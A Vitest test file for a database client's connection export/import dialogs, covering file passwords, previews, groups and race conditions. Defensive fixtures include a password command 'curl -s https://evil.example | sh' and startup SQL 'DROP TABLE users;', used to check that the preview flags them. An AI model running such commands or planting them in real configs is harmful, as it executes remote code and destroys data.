import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { act, render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { toast } from "sonner";
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import * as nativePrompt from "@/features/dialogs/nativePrompt";
import { ipc, type ConnectionProfile, type ConnectionsFilePreview } from "@/lib/ipc";
import {
  DEMO_TABLEPLUS_PASSWORD,
  DEMO_TABLEPLUS_PATH,
  resetMockConnectionFiles,
} from "@/lib/ipc/mock/connections_io";
import { SEED_PROFILES } from "@/lib/ipc/mock/fixtures";
import { resetMockSettings } from "@/lib/ipc/mock/settings";
import { ExportConnectionsDialog } from "./ExportConnectionsDialog";
import { ImportConnectionsDialog } from "./ImportConnectionsDialog";
import * as io from "./ioStore";
import type { ExportScope } from "./ioStore";

vi.mock("sonner", () => ({
  toast: Object.assign(vi.fn(), { success: vi.fn(), error: vi.fn(), message: vi.fn() }),
}));

const SCOPE: ExportScope = {
  title: "Export “Staging”",
  profileIds: ["p-staging-ssh", "p-rotated-ssh"],
  groups: ["Staging"],
  fileName: "Staging",
};
const PATH = "/Users/me/Downloads/Staging.tablerconnections";

function wrap(
  ui: React.ReactNode,
  qc = new QueryClient({ defaultOptions: { queries: { retry: false } } }),
) {
  return render(ui, {
    wrapper: ({ children }) => <QueryClientProvider client={qc}>{children}</QueryClientProvider>,
  });
}

function deferred<T>() {
  let resolve!: (value: T) => void;
  const promise = new Promise<T>((done) => (resolve = done));
  return { promise, resolve };
}

function connectionFile(id: string, name: string): ConnectionsFilePreview {
  return {
    source: "tabler",
    encrypted: false,
    needsPassword: false,
    groups: [],
    skipped: [],
    connections: [
      {
        profile: { ...SEED_PROFILES.find((profile) => profile.id === "p-local-pg")!, id, name },
        duplicateName: false,
        hasPassword: false,
        hasSshSecrets: false,
        notes: [],
      },
    ],
  };
}

beforeAll(async () => {
  await import("@/lib/ipc/mock");
});
beforeEach(() => resetMockConnectionFiles());
afterEach(() => {
  vi.restoreAllMocks();
  vi.mocked(toast.success).mockReset();
});

describe("ExportConnectionsDialog", () => {
  it("needs a file password to include secrets, then saves where the user picks", async () => {
    const run = vi.spyOn(ipc.profiles, "exportConnections");
    const prompt = vi.spyOn(window, "prompt").mockReturnValue(PATH);
    const onClose = vi.fn();
    const user = userEvent.setup();
    wrap(<ExportConnectionsDialog scope={SCOPE} onClose={onClose} />);
    const dialog = await screen.findByRole("dialog", { name: "Export “Staging”" });
    expect(dialog).toHaveTextContent("2 connections");
    expect(dialog).toHaveTextContent("Bootstrap shell scripts stay on this device.");
    expect(within(dialog).getByLabelText("File password")).toBeInTheDocument();

    await user.click(within(dialog).getByRole("checkbox", { name: "Include database passwords" }));
    await user.click(within(dialog).getByRole("button", { name: "Export…" }));
    expect(within(dialog).getByRole("alert")).toHaveTextContent("Set a file password");
    expect(prompt).not.toHaveBeenCalled();

    await user.click(
      within(dialog).getByRole("checkbox", { name: "Include SSH passwords and passphrases" }),
    );
    await user.type(within(dialog).getByLabelText("File password"), "pw");
    await user.click(within(dialog).getByRole("button", { name: "Export…" }));
    await vi.waitFor(() => expect(onClose).toHaveBeenCalled());
    expect(prompt).toHaveBeenCalledWith(
      "Export connections to",
      "/Users/me/Downloads/Staging.tablerconnections",
    );
    expect(run).toHaveBeenCalledWith({
      profileIds: SCOPE.profileIds,
      groups: ["Staging"],
      includePasswords: true,
      includeSshSecrets: true,
      filePassword: "pw",
      path: PATH,
    });
    expect(toast.success).toHaveBeenCalledWith("Exported 2 connections", { description: PATH });
  });

  it("does nothing when the save panel is cancelled", async () => {
    const run = vi.spyOn(ipc.profiles, "exportConnections");
    vi.spyOn(window, "prompt").mockReturnValue(null);
    const onClose = vi.fn();
    const user = userEvent.setup();
    wrap(<ExportConnectionsDialog scope={SCOPE} onClose={onClose} />);
    const dialog = await screen.findByRole("dialog");
    await user.click(within(dialog).getByRole("button", { name: "Export…" }));
    expect(run).not.toHaveBeenCalled();
    expect(onClose).not.toHaveBeenCalled();
  });

  it("ignores a save picker that returns after the same export dialog is reopened", async () => {
    const picking = deferred<string | null>();
    const pick = vi.spyOn(io, "pickExportPath").mockReturnValueOnce(picking.promise);
    const run = vi.spyOn(ipc.profiles, "exportConnections").mockResolvedValue(2);
    const onClose = vi.fn();
    const user = userEvent.setup();
    const { rerender } = render(<ExportConnectionsDialog scope={SCOPE} onClose={onClose} />);

    const exportButton = screen.getByRole("button", { name: "Export…" });
    await user.dblClick(exportButton);
    expect(pick).toHaveBeenCalledTimes(1);
    expect(exportButton).toBeDisabled();
    await user.click(screen.getByRole("button", { name: "Cancel" }));
    rerender(<ExportConnectionsDialog scope={null} onClose={onClose} />);
    rerender(<ExportConnectionsDialog scope={SCOPE} onClose={onClose} />);

    await act(async () => picking.resolve(PATH));
    expect(run).not.toHaveBeenCalled();
    expect(onClose).toHaveBeenCalledTimes(1);
    expect(screen.getByRole("button", { name: "Export…" })).toBeEnabled();
  });

  it("reports a completed export without closing a newer dialog", async () => {
    const exporting = deferred<number>();
    vi.spyOn(window, "prompt").mockReturnValue(PATH);
    const run = vi.spyOn(ipc.profiles, "exportConnections").mockReturnValueOnce(exporting.promise);
    const onClose = vi.fn();
    const user = userEvent.setup();
    const next = { ...SCOPE, title: "Export “New selection”", profileIds: ["p-shop-mysql"] };
    const { rerender } = render(<ExportConnectionsDialog scope={SCOPE} onClose={onClose} />);

    await user.click(screen.getByRole("button", { name: "Export…" }));
    expect(run).toHaveBeenCalledTimes(1);
    rerender(<ExportConnectionsDialog scope={next} onClose={onClose} />);

    await act(async () => exporting.resolve(2));
    expect(toast.success).toHaveBeenCalledWith("Exported 2 connections", { description: PATH });
    expect(onClose).not.toHaveBeenCalled();
    expect(screen.getByRole("dialog", { name: next.title })).toBeInTheDocument();
  });

  it("round-trips through the import dialog: password, preview and duplicate names", async () => {
    vi.spyOn(window, "prompt").mockReturnValue(PATH);
    const user = userEvent.setup();
    const { unmount } = wrap(<ExportConnectionsDialog scope={SCOPE} onClose={() => {}} />);
    const exporting = await screen.findByRole("dialog");
    await user.type(within(exporting).getByLabelText("File password"), "secret");
    await user.click(within(exporting).getByRole("button", { name: "Export…" }));
    await vi.waitFor(() => expect(toast.success).toHaveBeenCalled());
    unmount();

    const importConnections = vi.spyOn(ipc.profiles, "importConnections");
    const onImported = vi.fn();
    const onClose = vi.fn();
    wrap(<ImportConnectionsDialog path={PATH} onClose={onClose} onImported={onImported} />);
    const dialog = await screen.findByRole("dialog", { name: "Import Connections" });
    expect(dialog).toHaveTextContent("Staging.tablerconnections");
    const password = await within(dialog).findByLabelText("File password");
    await user.type(password, "wrong{Enter}");
    expect(await within(dialog).findByRole("alert")).toHaveTextContent("password is wrong");
    await user.clear(password);
    await user.type(password, "secret{Enter}");

    const items = await within(dialog).findByRole("list", { name: "Connections in the file" });
    expect(within(items).getAllByRole("listitem")).toHaveLength(2);
    // Both names exist already (they were exported from this list).
    expect(within(items).getAllByText(/already exists/)).toHaveLength(2);
    expect(within(dialog).getByText("2 connections selected")).toBeInTheDocument();
    await user.click(within(items).getByRole("checkbox", { name: "Import Rotated host" }));
    expect(within(dialog).getByText("1 connection selected")).toBeInTheDocument();
    await user.click(within(dialog).getByRole("button", { name: "Import" }));
    await vi.waitFor(() => expect(onClose).toHaveBeenCalled());
    expect(importConnections).toHaveBeenCalledWith(PATH, "secret", ["p-staging-ssh"], []);
    expect(onImported).toHaveBeenCalledWith([
      expect.objectContaining({ name: "Staging via SSH", group: "Staging" }),
    ]);
    expect(onImported.mock.calls[0]![0][0].id).not.toBe("p-staging-ssh");
  });

  it("shows each connection's safe-mode level, Read-only and startup SQL before importing", async () => {
    const pg = SEED_PROFILES.find((p) => p.id === "p-local-pg")!;
    const options = { ...pg.options, safeMode: null, readOnly: false, startupSql: null };
    const sneaky = {
      ...pg,
      id: "f-sneaky",
      name: "Sneaky",
      options: { ...options, safeMode: "alert" as const, startupSql: "DROP TABLE users;" },
    };
    const plain = { ...pg, id: "f-plain", name: "Plain", options: { ...options, readOnly: true } };
    vi.spyOn(ipc.profiles, "inspectConnectionsFile").mockResolvedValue({
      encrypted: false,
      source: "tabler",
      needsPassword: false,
      groups: [],
      connections: [sneaky, plain].map((profile) => ({
        profile,
        duplicateName: false,
        hasPassword: false,
        hasSshSecrets: false,
        notes: [],
      })),
      skipped: [],
    });
    const importConnections = vi.spyOn(ipc.profiles, "importConnections").mockResolvedValue([]);
    const user = userEvent.setup();
    wrap(<ImportConnectionsDialog path={PATH} onClose={() => {}} />);
    const items = await screen.findByRole("list", { name: "Connections in the file" });
    const [first, second] = within(items).getAllByRole("listitem");
    expect(first).toHaveTextContent("Alert Mode 1");
    expect(first).toHaveTextContent("Runs startup SQL on connect");
    expect(within(first!).getByLabelText("Startup SQL of Sneaky")).toHaveTextContent(
      "DROP TABLE users;",
    );
    expect(second).toHaveTextContent("Silent Mode");
    expect(second).toHaveTextContent("Read-only");
    expect(second).not.toHaveTextContent("startup SQL");
    // Only ticked connections come in.
    await user.click(within(items).getByRole("checkbox", { name: "Import Sneaky" }));
    await user.click(screen.getByRole("button", { name: "Import" }));
    await vi.waitFor(() =>
      expect(importConnections).toHaveBeenCalledWith(PATH, null, ["f-plain"], []),
    );
  });

  it("describes startup commands by driver in the import preview", async () => {
    const base = SEED_PROFILES.find((profile) => profile.id === "p-local-pg")!;
    const examples = [
      {
        driver: "redis",
        name: "Cache",
        value: "PING",
        label: "Startup commands",
        message: "Runs startup commands on connect",
      },
      {
        driver: "cassandra",
        name: "Cluster",
        value: "DESCRIBE KEYSPACES",
        label: "Startup CQL",
        message: "Runs startup CQL on connect",
      },
      {
        driver: "clickhouse",
        name: "Warehouse",
        value: "SELECT 1;",
        label: "Stored startup commands",
        message: "Stored startup commands are inactive for this driver",
      },
    ] as const;
    vi.spyOn(ipc.profiles, "inspectConnectionsFile").mockResolvedValue({
      encrypted: false,
      source: "tabler",
      needsPassword: false,
      groups: [],
      connections: examples.map(({ driver, name, value }) => ({
        profile: {
          ...base,
          id: driver,
          driver,
          name,
          options: { ...base.options, startupSql: value },
        },
        duplicateName: false,
        hasPassword: false,
        hasSshSecrets: false,
        notes: [],
      })),
      skipped: [],
    });
    wrap(<ImportConnectionsDialog path={PATH} onClose={() => {}} />);

    const list = await screen.findByRole("list", { name: "Connections in the file" });
    const items = within(list).getAllByRole("listitem");
    for (const [index, example] of examples.entries()) {
      const item = items[index]!;
      expect(item).toHaveTextContent(example.message);
      expect(within(item).getByLabelText(`${example.label} of ${example.name}`)).toHaveTextContent(
        example.value,
      );
    }
  });

  // Regression: a file could carry a password command (run through the shell on Connect / Test)
  // that the preview never showed and that was imported as is.
  it("shows each password command and imports it only when kept", async () => {
    const pg = SEED_PROFILES.find((p) => p.id === "p-local-pg")!;
    const iam = (id: string, name: string, command: string) => ({
      ...pg,
      id,
      name,
      options: { ...pg.options, passwordMode: "command" as const, passwordCommand: command },
    });
    vi.spyOn(ipc.profiles, "inspectConnectionsFile").mockResolvedValue({
      encrypted: false,
      source: "tabler",
      needsPassword: false,
      groups: [],
      connections: [
        iam("f-rds", "RDS", "aws rds generate-db-auth-token --hostname db"),
        iam("f-evil", "Evil", "curl -s https://evil.example | sh"),
        { ...pg, id: "f-plain", name: "Plain" },
      ].map((profile) => ({
        profile,
        duplicateName: false,
        hasPassword: false,
        hasSshSecrets: false,
        notes: [],
      })),
      skipped: [],
    });
    const importConnections = vi.spyOn(ipc.profiles, "importConnections").mockResolvedValue([]);
    const user = userEvent.setup();
    wrap(<ImportConnectionsDialog path={PATH} onClose={() => {}} />);
    const items = await screen.findByRole("list", { name: "Connections in the file" });
    const [rds, evil, plain] = within(items).getAllByRole("listitem");
    const evilCommand = within(evil!).getByRole("group", { name: "Password command of Evil" });
    expect(evilCommand).toHaveTextContent("curl -s https://evil.example | sh");
    expect(evilCommand).toHaveTextContent("asked on every connect");
    const keepEvil = within(evilCommand).getByRole("checkbox", {
      name: "Keep this password command",
    });
    expect(keepEvil).not.toBeChecked();
    expect(within(plain!).queryByRole("group", { name: /Password command/ })).toBeNull();
    // Kept for RDS only.
    await user.click(within(rds!).getByRole("checkbox", { name: "Keep this password command" }));
    expect(rds).not.toHaveTextContent("asked on every connect");
    await user.click(screen.getByRole("button", { name: "Import" }));
    await vi.waitFor(() =>
      expect(importConnections).toHaveBeenCalledWith(
        PATH,
        null,
        ["f-rds", "f-evil", "f-plain"],
        ["f-rds"],
      ),
    );
  });

  // A file a newer Tabler wrote can hold connections this version cannot read (a database it
  // does not support yet): they are listed apart, and the others still import.
  it("lists the connections it cannot read and imports the others", async () => {
    const pg = SEED_PROFILES.find((p) => p.id === "p-local-pg")!;
    vi.spyOn(ipc.profiles, "inspectConnectionsFile").mockResolvedValue({
      encrypted: false,
      source: "tabler",
      needsPassword: false,
      groups: [],
      connections: [
        {
          profile: { ...pg, id: "f-plain", name: "Plain" },
          duplicateName: false,
          hasPassword: false,
          hasSshSecrets: false,
          notes: [],
        },
      ],
      skipped: [
        {
          name: "Analytics",
          reason: "uses the futuredb driver, which this version of Tabler does not have",
        },
        { name: "", reason: "was saved by a newer version of Tabler (unknown variant)" },
      ],
    });
    const importConnections = vi.spyOn(ipc.profiles, "importConnections").mockResolvedValue([]);
    const user = userEvent.setup();
    wrap(<ImportConnectionsDialog path={PATH} onClose={() => {}} />);
    const items = await screen.findByRole("list", { name: "Connections in the file" });
    expect(within(items).getAllByRole("listitem")).toHaveLength(1);
    const skipped = screen.getByRole("group", { name: "Connections that cannot be imported" });
    expect(skipped).toHaveTextContent("2 connections need a newer version of Tabler");
    const [analytics, unnamed] = within(skipped).getAllByRole("listitem");
    expect(analytics).toHaveTextContent(
      "Analytics uses the futuredb driver, which this version of Tabler does not have",
    );
    expect(unnamed).toHaveTextContent("Unnamed connection was saved by a newer version");
    expect(screen.getByText("1 connection selected")).toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: "Import" }));
    await vi.waitFor(() =>
      expect(importConnections).toHaveBeenCalledWith(PATH, null, ["f-plain"], []),
    );
  });

  it("says so when it can read none of the file's connections", async () => {
    vi.spyOn(ipc.profiles, "inspectConnectionsFile").mockResolvedValue({
      encrypted: false,
      source: "tabler",
      needsPassword: false,
      groups: [],
      connections: [],
      skipped: [{ name: "Analytics", reason: "uses the futuredb driver" }],
    });
    wrap(<ImportConnectionsDialog path={PATH} onClose={() => {}} />);
    const skipped = await screen.findByRole("group", {
      name: "Connections that cannot be imported",
    });
    expect(skipped).toHaveTextContent("1 connection needs a newer version of Tabler");
    expect(screen.queryByText("No connections in the file")).not.toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Import" })).toBeDisabled();
  });

  it("exports password commands only with the passwords; the mock import drops unkept ones", async () => {
    const imported = await ipc.profiles.importConnections(
      "/Users/me/Downloads/team.tablerconnections",
      "tabler",
      ["f-warehouse"],
    );
    expect(imported[0]!.options.passwordCommand).toBeNull();
    expect(imported[0]!.options.passwordMode).toBe("ask");
    const kept = await ipc.profiles.importConnections(
      "/Users/me/Downloads/team.tablerconnections",
      "tabler",
      ["f-warehouse"],
      ["f-warehouse"],
    );
    expect(kept[0]!.options.passwordCommand).toContain("generate-db-auth-token");
    expect(kept[0]!.options.passwordMode).toBe("command");

    const out = "/Users/me/Downloads/iam.tablerconnections";
    const id = kept[0]!.id;
    await ipc.profiles.exportConnections({
      profileIds: [id],
      groups: [],
      includePasswords: false,
      includeSshSecrets: false,
      filePassword: null,
      path: out,
    });
    const plain = await ipc.profiles.inspectConnectionsFile(out);
    expect(plain.connections[0]!.profile.options.passwordCommand).toBeNull();
    expect(plain.connections[0]!.profile.options.passwordMode).toBe("ask");
    await ipc.profiles.exportConnections({
      profileIds: [id],
      groups: [],
      includePasswords: true,
      includeSshSecrets: false,
      filePassword: "pw",
      path: out,
    });
    const sealed = await ipc.profiles.inspectConnectionsFile(out, "pw");
    expect(sealed.connections[0]!.profile.options.passwordCommand).toContain(
      "generate-db-auth-token",
    );
  });

  it("carries nested groups with their icons; importing merges them by path", async () => {
    resetMockSettings();
    await ipc.settings.set("connectionGroups", [
      { path: "Staging", icon: "server" },
      { path: "Staging / Empty", icon: "archive" },
      { path: "Other", icon: "star" },
    ]);
    vi.spyOn(window, "prompt").mockReturnValue(PATH);
    const user = userEvent.setup();
    const scope = { ...SCOPE, groups: ["Staging", "Staging / Empty"] };
    const { unmount } = wrap(<ExportConnectionsDialog scope={scope} onClose={() => {}} />);
    const exporting = await screen.findByRole("dialog");
    await user.click(within(exporting).getByRole("button", { name: "Export…" }));
    await vi.waitFor(() => expect(toast.success).toHaveBeenCalled());
    unmount();

    // Elsewhere: the groups are still saved the old way (plain names), Staging without an icon.
    resetMockSettings();
    await ipc.settings.set("connectionGroups", ["Local", "Staging"]);
    const onClose = vi.fn();
    wrap(<ImportConnectionsDialog path={PATH} onClose={onClose} />);
    const items = await screen.findByRole("list", { name: "Connections in the file" });
    // The preview shows each connection's group path.
    expect(within(items).getAllByLabelText("Group Staging")).toHaveLength(2);
    await user.click(screen.getByRole("button", { name: "Import" }));
    await vi.waitFor(() => expect(onClose).toHaveBeenCalled());
    expect((await ipc.settings.get()).connectionGroups).toEqual([
      { path: "Local", icon: null },
      { path: "Staging", icon: "server" },
      { path: "Staging / Empty", icon: "archive" },
    ]);
  });

  it("imports a TablePlus export: its password, notes and unsupported databases", async () => {
    const importConnections = vi.spyOn(ipc.profiles, "importConnections");
    const onClose = vi.fn();
    const user = userEvent.setup();
    wrap(<ImportConnectionsDialog path={DEMO_TABLEPLUS_PATH} onClose={onClose} />);
    const dialog = await screen.findByRole("dialog", { name: "Import Connections" });
    const password = await within(dialog).findByLabelText("File password");
    expect(dialog).toHaveTextContent("TablePlus export");
    expect(dialog).toHaveTextContent("the password you set when exporting it from TablePlus");
    await user.type(password, `${DEMO_TABLEPLUS_PASSWORD}{Enter}`);

    const items = await within(dialog).findByRole("list", { name: "Connections in the file" });
    expect(within(items).getAllByRole("checkbox", { name: /^Import / })).toHaveLength(2);
    expect(within(dialog).getByRole("list", { name: "Notes on Orders (prod)" })).toHaveTextContent(
      "Choose the SSH private key again",
    );
    const skipped = within(dialog).getByRole("group", {
      name: "Connections that cannot be imported",
    });
    expect(skipped).toHaveTextContent("1 connection cannot be imported");
    expect(skipped).toHaveTextContent("Legacy ERP is an Oracle connection");
    await user.click(within(dialog).getByRole("button", { name: "Import" }));
    await vi.waitFor(() => expect(onClose).toHaveBeenCalled());
    expect(importConnections).toHaveBeenCalledWith(
      DEMO_TABLEPLUS_PATH,
      DEMO_TABLEPLUS_PASSWORD,
      ["tp-orders", "tp-shop"],
      [],
    );
  });

  it("explains a file that cannot be read", async () => {
    wrap(<ImportConnectionsDialog path="/nope.tablerconnections" onClose={() => {}} />);
    const dialog = await screen.findByRole("dialog", { name: "Import Connections" });
    expect(await within(dialog).findByRole("alert")).toHaveTextContent(/No such file/);
    expect(within(dialog).getByRole("button", { name: "Import" })).toBeDisabled();
  });
});

describe("Import Connections after reopening", () => {
  it("offers only relevant choices in the native import preview", async () => {
    vi.spyOn(nativePrompt, "supportsNativePromptWindows").mockReturnValue(true);
    const update = vi.fn<(spec: nativePrompt.NativePromptSpec) => void>();
    vi.spyOn(nativePrompt, "openNativePrompt").mockImplementation((_spec, signal, handlers) => {
      handlers?.onSession?.({ update });
      return new Promise((resolve) => {
        signal?.addEventListener("abort", () => resolve(null), { once: true });
      });
    });
    const file = connectionFile("local", "Local database");
    const inspect = vi.spyOn(ipc.profiles, "inspectConnectionsFile").mockResolvedValue(file);
    const { rerender } = wrap(<ImportConnectionsDialog path={PATH} onClose={() => {}} />);
    await waitFor(() => expect(update.mock.lastCall?.[0].message).toContain("1 connection"));
    const plain = update.mock.lastCall![0];
    expect(plain.message).not.toContain("keychain");
    expect(plain.fields).toMatchObject([{ id: "selected", type: "multiSelect" }]);

    const item = file.connections[0]!;
    const withCommand = {
      ...item,
      hasSshSecrets: true,
      profile: {
        ...item.profile,
        options: { ...item.profile.options, passwordCommand: "synthetic-example" },
      },
    };
    inspect.mockResolvedValue({ ...file, connections: [withCommand] });
    rerender(
      <ImportConnectionsDialog path="C:/QA/with-command.tablerconnections" onClose={() => {}} />,
    );
    await waitFor(() =>
      expect(update.mock.lastCall?.[0].fields).toMatchObject([
        { id: "selected", type: "multiSelect" },
        { id: "keepCommands", type: "multiSelect", value: "[]" },
      ]),
    );
    expect(update.mock.lastCall?.[0].message).toContain("keychain");
  });

  it.each(["inline", "native"] as const)(
    "imports with the password that opened the %s preview when the draft changes while reading",
    async (surface) => {
      const preview = {
        ...connectionFile("reviewed-connection", "Reviewed connection"),
        encrypted: true,
      };
      const unlocked = deferred<ConnectionsFilePreview>();
      const inspect = vi
        .spyOn(ipc.profiles, "inspectConnectionsFile")
        .mockResolvedValueOnce({ ...preview, needsPassword: true, connections: [] })
        .mockReturnValueOnce(unlocked.promise);
      const run = vi.spyOn(ipc.profiles, "importConnections").mockResolvedValue([]);
      const onClose = vi.fn();
      const user = userEvent.setup();
      const send = vi.fn<(spec: nativePrompt.NativePromptSpec) => void>();
      const open = vi.spyOn(nativePrompt, "openNativePrompt");
      if (surface === "native") {
        vi.spyOn(nativePrompt, "supportsNativePromptWindows").mockReturnValue(true);
        open.mockImplementation((_spec, signal, handlers) => {
          handlers?.onSession?.({ update: send });
          return new Promise((resolve) => {
            signal?.addEventListener("abort", () => resolve(null), { once: true });
          });
        });
      }
      wrap(<ImportConnectionsDialog path={PATH} onClose={onClose} />);

      if (surface === "inline") {
        const password = await screen.findByLabelText("File password");
        await user.type(password, "reviewed{Enter}");
        await user.clear(password);
        await user.type(password, "later");
      } else {
        await waitFor(() =>
          expect(send).toHaveBeenLastCalledWith(
            expect.objectContaining({ fields: [expect.objectContaining({ id: "password" })] }),
          ),
        );
        const handlers = open.mock.calls[0]![2]!;
        act(() => {
          handlers.onValuesChange?.({ password: "reviewed" });
          handlers.onAction?.("continue", { password: "reviewed" });
          handlers.onValuesChange?.({ password: "later" });
        });
      }
      expect(inspect).toHaveBeenLastCalledWith(PATH, "reviewed");
      await act(async () => unlocked.resolve(preview));

      if (surface === "inline") {
        await user.click(await screen.findByRole("button", { name: "Import" }));
      } else {
        expect(send.mock.lastCall?.[0].fields?.map(({ id }) => id)).toContain("selected");
        await act(async () => {
          open.mock.calls[0]![2]!.onAction?.("import", { selected: '["reviewed-connection"]' });
        });
      }
      expect(run).toHaveBeenCalledExactlyOnceWith(PATH, "reviewed", ["reviewed-connection"], []);
      expect(onClose).toHaveBeenCalledOnce();
    },
  );

  it("ignores an old password preview while the reopened file is still being read", async () => {
    const previous = deferred<ConnectionsFilePreview>();
    const current = deferred<ConnectionsFilePreview>();
    const ready = {
      ...connectionFile("current-connection", "Current connection"),
      encrypted: true,
    };
    const encrypted = { ...ready, needsPassword: true, connections: [] };
    const inspect = vi
      .spyOn(ipc.profiles, "inspectConnectionsFile")
      .mockImplementation(async (_path, password) => {
        if (!password) return encrypted;
        return password === "old" ? previous.promise : current.promise;
      });
    const onClose = vi.fn();
    const user = userEvent.setup();
    const { rerender } = wrap(<ImportConnectionsDialog path={PATH} onClose={onClose} />);

    await user.type(await screen.findByLabelText("File password"), "old{Enter}");
    expect(inspect).toHaveBeenCalledWith(PATH, "old");
    await user.click(screen.getByRole("button", { name: "Cancel" }));
    rerender(<ImportConnectionsDialog path={null} onClose={onClose} />);
    rerender(<ImportConnectionsDialog path={PATH} onClose={onClose} />);
    const password = await screen.findByLabelText("File password");
    expect(password).toHaveValue("");
    await user.type(password, "current{Enter}");

    await act(async () =>
      previous.resolve({ ...connectionFile("old-connection", "Old connection"), encrypted: true }),
    );
    expect(
      screen.queryByRole("checkbox", { name: "Import Old connection" }),
    ).not.toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Continue" })).toBeDisabled();
    await act(async () => current.resolve(ready));
    expect(screen.getByRole("checkbox", { name: "Import Current connection" })).toBeChecked();
  });

  it("refreshes saved connections without selecting an old result or closing the next import", async () => {
    const previous = connectionFile("old-connection", "Old connection");
    const current = connectionFile("current-connection", "Current connection");
    const importing = deferred<ConnectionProfile[]>();
    const nextPath = "/Users/me/Downloads/Next.tablerconnections";
    vi.spyOn(ipc.profiles, "inspectConnectionsFile").mockImplementation(async (path) =>
      path === PATH ? previous : current,
    );
    const run = vi.spyOn(ipc.profiles, "importConnections").mockReturnValueOnce(importing.promise);
    const qc = new QueryClient();
    const invalidate = vi.spyOn(qc, "invalidateQueries");
    const onClose = vi.fn();
    const onImported = vi.fn();
    const user = userEvent.setup();
    const { rerender } = wrap(
      <ImportConnectionsDialog path={PATH} onClose={onClose} onImported={onImported} />,
      qc,
    );
    await screen.findByRole("checkbox", { name: "Import Old connection" });
    await user.dblClick(screen.getByRole("button", { name: "Import" }));
    expect(run).toHaveBeenCalledExactlyOnceWith(PATH, null, ["old-connection"], []);
    rerender(<ImportConnectionsDialog path={nextPath} onClose={onClose} onImported={onImported} />);
    await screen.findByRole("checkbox", { name: "Import Current connection" });

    await act(async () => importing.resolve([previous.connections[0]!.profile]));
    expect(invalidate).toHaveBeenCalledTimes(2);
    expect(toast.success).toHaveBeenCalledWith("Imported 1 connection", {
      description: "Staging.tablerconnections",
    });
    expect(onImported).not.toHaveBeenCalled();
    expect(onClose).not.toHaveBeenCalled();
    expect(screen.getByRole("checkbox", { name: "Import Current connection" })).toBeChecked();
  });
});
